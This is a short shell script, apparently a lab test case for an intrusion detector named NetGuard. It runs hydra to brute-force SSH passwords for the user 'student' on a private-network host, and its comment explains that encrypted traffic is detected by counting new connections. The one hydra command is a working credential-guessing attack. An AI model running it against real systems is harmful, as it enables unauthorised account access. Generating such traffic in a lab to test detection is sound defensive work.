#!/bin/sh
# SSH brute force (SHOULD): encrypted, so NetGuard counts new connections instead of replies.
cd /tmp && exec hydra -l student -P /wordlists/passwords.txt -t 4 -I -f ssh://${1:-172.16.0.66}
